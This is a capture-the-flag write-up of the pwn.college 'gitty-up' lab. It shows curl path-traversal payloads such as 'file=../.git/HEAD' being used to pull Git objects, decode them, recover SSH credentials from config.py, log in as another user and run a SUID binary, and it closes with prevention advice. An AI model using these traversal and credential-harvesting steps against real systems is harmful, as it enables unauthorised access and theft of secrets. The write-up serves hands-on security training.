# pwn.college — Gitty Up

## Git Repository Exposure, Path Traversal and Credential Disclosure

| Field | Details |
|---|---|
| Platform | pwn.college |
| Challenge | gitty-up |
| Category | Web Security / Linux |
| Difficulty | Challenge-dependent |
| Status | Completed |
| Main tools | SSH, curl, Linux, Python 3, Git concepts |

---

## 1. Introduction

The objective of this challenge was to investigate a vulnerable web application, discover how it exposed internal Git repository files, recover credentials, and use those credentials to access another service.

The challenge description provided an important clue:

> Everyone knows about GitHub, seems like everyone trusts GitHub. Should we trust ourselves on handling everything securely?

The application also hinted that developers sometimes leave their `.git` directories exposed on servers.

My investigation focused on the Flask application running on port `8000`.

## 2. Connecting to the challenge

I connected to the pwn.college environment using SSH:

```bash
ssh -i key hacker@dojo.pwn.college
```

After connecting, I was placed in the challenge environment:

```text
ubuntu@basics~gitty-up:~$
```

## 3. Initial reconnaissance

The challenge instructions recommended identifying users, open ports and running services.

I inspected the available users:

```bash
cat /etc/passwd
```

I also checked listening network services:

```bash
netstat -tnulp
```

The relevant services included:

- Port `2222`: SSH
- Port `7681`: ttyd
- Port `8000`: Flask web application

The web application on port `8000` became my primary investigation target.

## 4. Enumerating the Flask application

I first inspected the HTTP response:

```bash
curl -i http://localhost:8000/
```

The application responded with:

```text
Welcome to Git-LFI Challenge
```

I then requested the hint endpoint:

```bash
curl http://localhost:8000/hint
```

The hint indicated that the application provided a `/view` endpoint that could read files and that Git internals might be accessible.

This suggested a possible file-reading or path traversal vulnerability.

## 5. Investigating the `/view` endpoint

The endpoint accepted a filename through a query parameter:

```text
/view?file=FILENAME
```

I tested the endpoint with an accessible log file:

```bash
curl -G http://localhost:8000/view \
  --data-urlencode "file=access.log"
```

The application returned the log contents.

### Understanding the command

- `curl`: Sends HTTP requests.
- `-G`: Sends supplied data as URL query parameters using GET.
- `--data-urlencode`: Safely URL-encodes the parameter.
- `file=access.log`: Specifies the requested file.

## 6. Discovering path traversal

The application was intended to read files from its logs directory.

I tested whether directory traversal was possible:

```bash
curl -i -G http://localhost:8000/view \
  --data-urlencode "file=../.git/HEAD"
```

The application returned HTTP `200 OK` and Base64-encoded content.

I also tested:

```bash
curl -i -G http://localhost:8000/view \
  --data-urlencode "file=logs/../.git/HEAD"
```

This returned:

```text
403 FORBIDDEN
Access denied
```

The two paths were treated differently by the application's filtering logic.

The successful request demonstrated that Git metadata could be retrieved through the web application.

**Finding:** Path traversal resulting in access to files outside the intended logs directory.

## 7. Decoding the Git HEAD file

The returned content was Base64-encoded.

I decoded it:

```bash
echo 'BASE64_DATA' | base64 -d
```

The output identified the repository's current branch reference:

```text
ref: refs/heads/master
```

### Why this mattered

Git's `HEAD` file identifies the currently checked-out branch or commit reference.

The next step was to retrieve the branch reference itself.

## 8. Retrieving the master branch reference

I requested the branch reference:

```bash
curl -s -G http://localhost:8000/view \
  --data-urlencode "file=../.git/refs/heads/master"
```

The server returned Base64-encoded content.

I decoded it:

```bash
echo 'BASE64_DATA' | base64 -d
```

This revealed the Git commit identifier.

**Sensitive value:** `[REDACTED]`

## 9. Understanding Git object storage

Git stores repository data in objects.

The four main Git object types are:

| Object | Purpose |
|---|---|
| Commit | Records a repository snapshot and its history |
| Tree | Stores directory entries and references to files |
| Blob | Stores file contents |
| Tag | Names another Git object |

Git uses SHA-1 object identifiers in this repository.

To locate an object, the first two characters of its hash form the directory name. The remaining characters form the filename.

For example, a Git object identifier is divided into this structure:

```text
<first-two-characters>/<remaining-characters>
```

## 10. Retrieving the commit object

Using the recovered commit identifier, I requested its object through the vulnerable endpoint:

```bash
curl -s -G http://localhost:8000/view \
  --data-urlencode "file=../.git/objects/[REDACTED]"
```

The application returned Base64-encoded data.

Unlike the earlier reference files, Git objects are compressed using zlib.

I therefore needed two operations:

1. Base64 decoding.
2. Zlib decompression.

I used Python 3:

```bash
echo 'BASE64_DATA' \
| base64 -d \
| python3 -c 'import sys,zlib; print(zlib.decompress(sys.stdin.buffer.read()).decode("utf-8", errors="replace"))'
```

The decoded commit revealed a tree reference and the following commit message:

```text
Initial commit: vulnerable app, config hidden in Git, dummy logs
```

The commit message gave us an important clue:

```text
config hidden in Git
```

The tree reference provided the next object to investigate.

**Sensitive object identifiers:** `[REDACTED]`

## 11. Retrieving and inspecting the Git tree

The tree object contained directory entries and references to other Git objects.

I retrieved it through the vulnerable endpoint:

```bash
curl -s -G http://localhost:8000/view \
  --data-urlencode "file=../.git/objects/[REDACTED]"
```

After Base64 decoding and zlib decompression, I inspected the binary structure:

```bash
echo 'BASE64_DATA' \
| base64 -d \
| python3 -c 'import sys,zlib; print(repr(zlib.decompress(sys.stdin.buffer.read())))'
```

The output revealed three entries:

```text
app.py
config.py
logs
```

The important entry was:

```text
config.py
```

Its Git blob identifier was recovered from the tree.

**Sensitive object identifier:** `[REDACTED]`

### Understanding Git tree entries

A Git tree contains:

- File permissions and modes.
- Filenames.
- Object identifiers.

The file contents are stored separately in Git blob objects.

That is why I needed the `config.py` blob identifier before retrieving the actual configuration.

## 12. Retrieving config.py

I used the blob identifier to construct its Git object path:

```text
[REDACTED]
```

Then requested the object:

```bash
curl -s -G http://localhost:8000/view \
  --data-urlencode "file=../.git/objects/[REDACTED]"
```

The response was another Base64-encoded Git object.

I decoded and decompressed it:

```bash
echo 'BASE64_DATA' \
| base64 -d \
| python3 -c 'import sys,zlib; print(zlib.decompress(sys.stdin.buffer.read()).decode())'
```

The recovered configuration contained:

```python
# Configuration for internal service

SSH_USER = "alice"
SSH_PASS = "[REDACTED]"
NEXT_HOST = "127.0.0.1"
NEXT_PORT = 2222
```

This was the major discovery.

The application exposed its Git repository, and the repository contained credentials for an internal SSH service.

**Finding:** Sensitive credentials had been committed to Git and could be recovered from the exposed Git object database.

## 13. Accessing Alice's SSH account

The configuration identified:

- Username: `alice`
- Host: `127.0.0.1`
- Port: `2222`
- Password: Recovered from the exposed configuration (redacted in this report)

I connected from the challenge environment:

```bash
ssh alice@localhost -p 2222
```

I entered the recovered password when prompted.

SSH authentication succeeded, and I obtained an Alice shell:

```text
alice@basics~gitty-up:~$
```

This demonstrated how the information disclosure vulnerability could lead to access to another account.

## 14. Investigating Alice's home directory

I listed the files:

```bash
ls -la
```

Among the files, I found:

```text
-rwsr-xr-x 1 root root 1101 Jul 17 2025 run_me
```

The important detail was:

```text
-rwsr-xr-x
```

The `s` in the owner's execute position indicates the Set User ID (SUID) permission.

The file was owned by root:

```text
root root
```

Therefore, when executed, the program runs with the file owner's effective user ID, subject to its implementation.

## 15. Executing run_me

I executed the program:

```bash
./run_me
```

The program displayed:

```text
Welcome to Alice's System

You did it, you got into Alice's system!
Lets get you the flag -
```

It then printed the challenge flag.

The challenge was completed successfully.

## 16. Attack chain summary

The complete investigation followed this sequence:

```text
pwn.college SSH access
        |
        v
Reconnaissance
        |
        v
Flask application on port 8000
        |
        v
/view endpoint investigation
        |
        v
Path traversal using ../
        |
        v
Access to .git/HEAD
        |
        v
Retrieve master branch reference
        |
        v
Retrieve Git commit object
        |
        v
Retrieve Git tree object
        |
        v
Discover config.py
        |
        v
Recover Alice's SSH credentials
        |
        v
SSH access on port 2222
        |
        v
Discover SUID run_me
        |
        v
Execute run_me
        |
        v
CHALLENGE COMPLETED
```

## 17. Vulnerabilities and security lessons

| Security issue | Impact |
|---|---|
| Path traversal | Allowed access outside the intended directory |
| Exposed Git repository | Revealed internal repository metadata and objects |
| Information disclosure | Exposed application source and configuration |
| Hardcoded credentials | Allowed recovery of Alice's SSH credentials |
| Insecure secret management | Secrets were stored in version control |

### How to prevent these issues

**1. Prevent path traversal**

- Never trust user-supplied file paths.
- Restrict file access to a fixed directory.
- Resolve and validate paths before opening files.
- Use allowlists for permitted filenames.

**2. Protect Git repositories**

- Never expose `.git` directories through a public web server.
- Configure deployment processes to exclude repository metadata.
- Review web-server access rules.

**3. Manage secrets securely**

- Do not commit passwords, API keys, or private credentials.
- Use environment variables or a dedicated secrets manager.
- Rotate credentials if they have been exposed.
- Remove compromised secrets from repository history where necessary.

**4. Review SUID executables**

- Minimize the number of SUID programs.
- Audit their ownership, permissions, and implementation.
- Avoid unnecessary privileged execution.

## 18. What I learned

Through this challenge, I practiced:

- HTTP enumeration using `curl`.
- Understanding query parameters and HTTP responses.
- Recognizing path traversal behavior.
- Understanding Git's internal object structure.
- Decoding Base64 data.
- Decompressing zlib-compressed data using Python.
- Inspecting Git commit and tree objects.
- Identifying exposed credentials.
- Connecting to an SSH service using recovered credentials.
- Recognizing Linux SUID permissions.

The most important lesson was that Git repository metadata can reveal much more than developers expect. Even when a sensitive file is not directly available through an application's normal interface, its contents may remain recoverable from Git objects.

---

## 19. Challenge result

**Status: COMPLETED**

**Flag:** `[REDACTED]`

*This write-up documents my practical investigation of Git repository exposure, path traversal, credential disclosure, and Linux privilege-related concepts in the pwn.college lab.*
